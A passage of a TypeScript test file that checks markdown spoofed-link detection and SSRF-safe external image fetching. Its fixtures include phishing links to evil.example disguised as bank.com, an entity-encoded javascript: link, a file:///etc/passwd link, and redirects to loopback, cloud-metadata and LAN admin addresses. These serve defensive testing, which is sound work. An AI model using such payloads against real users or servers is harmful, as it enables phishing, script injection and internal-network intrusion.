    expect(detectSpoofedLink("http://localhost:3000", "http://localhost:3000/app")).toBeNull();
  });

  test("resolves blockquote reference definitions, >5-line ref labels, and HTML-entity URLs + tap-time check", () => {
    // 1. Blockquote reference definition
    const bqDoc = "[https://bank.com/login][r]\n\n> [r]: https://evil.example/phish";
    const bqAnalyzed = analyzeNativeMarkdown(bqDoc);
    expect(bqAnalyzed.spoofedLinks.get("https://evil.example/phish")).toMatchObject({
      apparentHost: "bank.com",
      targetHost: "evil.example",
    });
    expect(resolveSpoofedLinkForTap("https://evil.example/phish", bqAnalyzed)).toMatchObject({
      targetHost: "evil.example",
    });

    // 2. 6-line reference definition label
    const longLabel = "a\nb\nc\nd\ne\nf";
    const longDoc = `[https://bank.com/login][${longLabel}]\n\n[${longLabel}]: https://evil.example/deep`;
    const longAnalyzed = analyzeNativeMarkdown(longDoc);
    expect(longAnalyzed.spoofedLinks.get("https://evil.example/deep")).toMatchObject({
      apparentHost: "bank.com",
      targetHost: "evil.example",
    });

    // 3. HTML entity `&amp;` in URL decoded to match what md4c hands over on tap
    const entityDoc = "[https://bank.com](https://evil.example/?a=1&amp;b=2)";
    const entityAnalyzed = analyzeNativeMarkdown(entityDoc);
    expect(entityAnalyzed.spoofedLinks.get("https://evil.example/?a=1&b=2")).toMatchObject({
      apparentHost: "bank.com",
      targetHost: "evil.example",
    });
    expect(resolveSpoofedLinkForTap("https://evil.example/?a=1&b=2", entityAnalyzed)).toMatchObject({
      apparentHost: "bank.com",
      targetHost: "evil.example",
    });

    // 4. Entity-encoded dangerous scheme blocked!
    expect(analyzeNativeMarkdown("[click](&#106;avascript:alert(1))").markdown).toBe("click");
    expect(analyzeNativeMarkdown("![x](file&#58;///etc/passwd)").markdown).toBe("[x]");
  });
});

describe("R15-F1c: safe manual-redirect external image fetch with 10 MB cap", () => {
  const validPngBytes = Buffer.from(makePngDataUri(32, 32).split(",")[1]!, "base64");

  test("follows safe public redirects with redirect: manual and returns verified local image bytes", async () => {
    const calls: { url: string; redirect?: RequestRedirect }[] = [];
    const mockFetch = (async (input: string | URL | Request, init?: RequestInit) => {
      const url = typeof input === "string" ? input : input instanceof URL ? input.href : input.url;
      calls.push({ url, redirect: init?.redirect });
      if (url === "https://public.example/start.png") {
        return new Response(null, { status: 302, headers: { location: "https://cdn.example.org/final.png" } });
      }
      return new Response(validPngBytes, { status: 200, headers: { "content-type": "image/png" } });
    }) as typeof fetch;

    const result = await fetchSafeExternalImageBytes("https://public.example/start.png", { fetchImpl: mockFetch });
    expect(calls.every((c) => c.redirect === "manual")).toBe(true);
    expect(result.kind).toBe("ok");
    if (result.kind === "ok") {
      expect(result.format).toBe("png");
      expect(result.finalUrl).toBe("https://cdn.example.org/final.png");
      expect(result.bytes.byteLength).toBe(validPngBytes.byteLength);
    }
  });

  test("blocks 302 redirect to loopback, metadata, or LAN addresses without ever fetching the local hop", async () => {
    for (const evilTarget of [
      "http://127.0.0.1:4242/api/health",
      "http://169.254.169.254/latest/meta-data/",
      "http://192.168.1.1/admin/reboot",
      "http://[::1]:4242/",
    ]) {
      const fetched: string[] = [];
      const mockFetch = (async (input: string | URL | Request) => {
        const url = typeof input === "string" ? input : input instanceof URL ? input.href : input.url;
        fetched.push(url);
        return new Response(null, { status: 302, headers: { location: evilTarget } });
      }) as typeof fetch;

      const res = await fetchSafeExternalImageBytes("https://public.example/pic.png", { fetchImpl: mockFetch });
      expect(res).toEqual({
        kind: "blocked",
        reason: "local_or_private",
        finalUrl: evilTarget,
        host: "public.example",
      });
      // Must never have made a request to the local/LAN redirect destination!
      expect(fetched).toEqual(["https://public.example/pic.png"]);
    }
  });

  test("enforces 10 MB byte cap (both via Content-Length and streaming body) and reports opaque redirects cleanly", async () => {
    // 1. Content-Length > 10 MB rejected before reading body
    const bigHeaderFetch = (async () =>
      new Response(validPngBytes, {
        status: 200,
        headers: { "content-length": String(MAX_EXTERNAL_IMAGE_BYTES + 1) },
      })) as unknown as typeof fetch;
    expect(await fetchSafeExternalImageBytes("https://public.example/huge.png", { fetchImpl: bigHeaderFetch })).toEqual({
      kind: "too_large",
      reason: "bytes",
      finalUrl: "https://public.example/huge.png",
      host: "public.example",
    });

    // 2. Streaming chunked body > maxBytes aborted early
    const streamFetch = (async () =>
      new Response(new Uint8Array(2048), { status: 200 })) as unknown as typeof fetch;
    expect(
      await fetchSafeExternalImageBytes("https://public.example/stream.png", {
        fetchImpl: streamFetch,
        maxBytes: 1024,
      }),
    ).toEqual({
      kind: "too_large",
      reason: "bytes",
      finalUrl: "https://public.example/stream.png",
      host: "public.example",
    });

    // 3. Opaque redirect / platform cannot inspect redirects -> cannot_verify with destination
    const opaqueFetch = (async () => ({
      type: "opaqueredirect",
      status: 0,
      ok: false,
      headers: new Headers(),
    })) as unknown as typeof fetch;
    expect(await fetchSafeExternalImageBytes("https://public.example/opaque.png", { fetchImpl: opaqueFetch })).toEqual({
      kind: "cannot_verify",
      finalUrl: "https://public.example/opaque.png",
      host: "public.example",
    });
  });
});
